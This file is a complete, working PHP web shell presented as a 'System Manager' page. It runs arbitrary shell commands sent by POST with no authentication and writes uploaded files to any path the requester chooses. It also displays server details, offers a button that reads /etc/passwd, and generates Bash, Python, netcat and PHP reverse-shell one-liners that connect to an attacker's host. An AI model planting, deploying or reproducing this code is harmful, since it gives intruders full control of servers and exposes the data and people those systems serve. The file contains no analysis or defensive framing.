<?php
/**
 * Advanced PHP Web Shell with File Operations
 * Features: Command execution, file upload, file manager, system info
 * Risk: CRITICAL - Complete System Compromise
 */

error_reporting(0);
set_time_limit(0);

function executeCommand($cmd) {
    if(function_exists('system')) {
        ob_start();
        system($cmd);
        return ob_get_clean();
    } elseif(function_exists('shell_exec')) {
        return shell_exec($cmd);
    } elseif(function_exists('exec')) {
        exec($cmd, $output);
        return implode("\n", $output);
    } elseif(function_exists('passthru')) {
        ob_start();
        passthru($cmd);
        return ob_get_clean();
    }
    return "All execution functions are disabled.";
}

if(isset($_POST['cmd'])) {
    $output = executeCommand($_POST['cmd']);
    echo json_encode(['output' => $output]);
    exit;
}

if(isset($_FILES['file'])) {
    $target = $_POST['upload_path'] . basename($_FILES['file']['name']);
    if(move_uploaded_file($_FILES['file']['tmp_name'], $target)) {
        echo json_encode(['success' => true, 'message' => 'File uploaded successfully']);
    } else {
        echo json_encode(['success' => false, 'message' => 'Upload failed']);
    }
    exit;
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>System Manager</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Courier New', monospace; background: #0a0a0a; color: #0f0; }
        .container { max-width: 1200px; margin: 0 auto; padding: 20px; }
        h1 { color: #0f0; text-align: center; padding: 20px; border-bottom: 2px solid #0f0; }
        .section { background: #1a1a1a; margin: 20px 0; padding: 20px; border: 1px solid #0f0; }
        .section h2 { color: #0f0; margin-bottom: 15px; }
        input[type="text"], textarea { width: 100%; padding: 10px; background: #000; color: #0f0; border: 1px solid #0f0; font-family: monospace; }
        textarea { min-height: 100px; }
        button { padding: 10px 20px; background: #0f0; color: #000; border: none; cursor: pointer; font-weight: bold; margin: 5px; }
        button:hover { background: #0c0; }
        .output { background: #000; padding: 15px; margin-top: 10px; border: 1px solid #0f0; min-height: 50px; white-space: pre-wrap; word-wrap: break-word; }
        .info-grid { display: grid; grid-template-columns: 200px 1fr; gap: 10px; }
        .info-label { color: #0f0; font-weight: bold; }
    </style>
</head>
<body>
    <div class="container">
        <h1>⚠ SYSTEM MANAGER ⚠</h1>
        
        <!-- System Information -->
        <div class="section">
            <h2>📊 System Information</h2>
            <div class="info-grid">
                <div class="info-label">OS:</div>
                <div><?php echo php_uname(); ?></div>
                <div class="info-label">Server:</div>
                <div><?php echo $_SERVER['SERVER_SOFTWARE']; ?></div>
                <div class="info-label">PHP Version:</div>
                <div><?php echo phpversion(); ?></div>
                <div class="info-label">Current User:</div>
                <div><?php echo get_current_user(); ?></div>
                <div class="info-label">Current Dir:</div>
                <div><?php echo getcwd(); ?></div>
                <div class="info-label">Server IP:</div>
                <div><?php echo $_SERVER['SERVER_ADDR']; ?></div>
            </div>
        </div>

        <!-- Command Execution -->
        <div class="section">
            <h2>💻 Command Execution</h2>
            <input type="text" id="cmdInput" placeholder="Enter command (e.g., ls -la, whoami, id)" />
            <button onclick="execCmd()">Execute</button>
            <button onclick="quickCmd('whoami')">whoami</button>
            <button onclick="quickCmd('id')">id</button>
            <button onclick="quickCmd('pwd')">pwd</button>
            <button onclick="quickCmd('ls -la')">ls -la</button>
            <button onclick="quickCmd('cat /etc/passwd')">passwd</button>
            <div class="output" id="output">Output will appear here...</div>
        </div>

        <!-- File Upload -->
        <div class="section">
            <h2>📤 File Upload</h2>
            <input type="text" id="uploadPath" placeholder="Upload path (default: current directory)" value="./" />
            <input type="file" id="fileInput" />
            <button onclick="uploadFile()">Upload File</button>
            <div class="output" id="uploadOutput"></div>
        </div>

        <!-- Reverse Shell Generator -->
        <div class="section">
            <h2>🔄 Reverse Shell Commands</h2>
            <input type="text" id="revHost" placeholder="Your IP" />
            <input type="text" id="revPort" placeholder="Your Port" value="4444" />
            <button onclick="generateBash()">Bash</button>
            <button onclick="generatePython()">Python</button>
            <button onclick="generateNC()">Netcat</button>
            <button onclick="generatePHP()">PHP</button>
            <div class="output" id="revOutput"></div>
        </div>
    </div>

    <script>
        function execCmd() {
            const cmd = document.getElementById('cmdInput').value;
            if(!cmd) return;
            
            document.getElementById('output').textContent = 'Executing...';
            
            fetch('', {
                method: 'POST',
                headers: {'Content-Type': 'application/x-www-form-urlencoded'},
                body: 'cmd=' + encodeURIComponent(cmd)
            })
            .then(r => r.json())
            .then(data => {
                document.getElementById('output').textContent = data.output || 'No output';
            })
            .catch(e => {
                document.getElementById('output').textContent = 'Error: ' + e;
            });
        }

        function quickCmd(cmd) {
            document.getElementById('cmdInput').value = cmd;
            execCmd();
        }

        function uploadFile() {
            const file = document.getElementById('fileInput').files[0];
            const path = document.getElementById('uploadPath').value;
            
            if(!file) {
                alert('Please select a file');
                return;
            }
            
            const formData = new FormData();
            formData.append('file', file);
            formData.append('upload_path', path);
            
            document.getElementById('uploadOutput').textContent = 'Uploading...';
            
            fetch('', {
                method: 'POST',
                body: formData
            })
            .then(r => r.json())
            .then(data => {
                document.getElementById('uploadOutput').textContent = data.message;
            })
            .catch(e => {
                document.getElementById('uploadOutput').textContent = 'Error: ' + e;
            });
        }

        function generateBash() {
            const host = document.getElementById('revHost').value;
            const port = document.getElementById('revPort').value;
            if(!host) { alert('Enter IP'); return; }
            document.getElementById('revOutput').textContent = 
                `bash -i >& /dev/tcp/${host}/${port} 0>&1`;
        }

        function generatePython() {
            const host = document.getElementById('revHost').value;
            const port = document.getElementById('revPort').value;
            if(!host) { alert('Enter IP'); return; }
            document.getElementById('revOutput').textContent = 
                `python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${host}",${port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'`;
        }

        function generateNC() {
            const host = document.getElementById('revHost').value;
            const port = document.getElementById('revPort').value;
            if(!host) { alert('Enter IP'); return; }
            document.getElementById('revOutput').textContent = 
                `nc -e /bin/sh ${host} ${port}\n\nOR\n\nrm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${host} ${port} >/tmp/f`;
        }

        function generatePHP() {
            const host = document.getElementById('revHost').value;
            const port = document.getElementById('revPort').value;
            if(!host) { alert('Enter IP'); return; }
            document.getElementById('revOutput').textContent = 
                `php -r '$sock=fsockopen("${host}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'`;
        }

        document.getElementById('cmdInput').addEventListener('keypress', function(e) {
            if(e.key === 'Enter') execCmd();
        });
    </script>
</body>
</html>
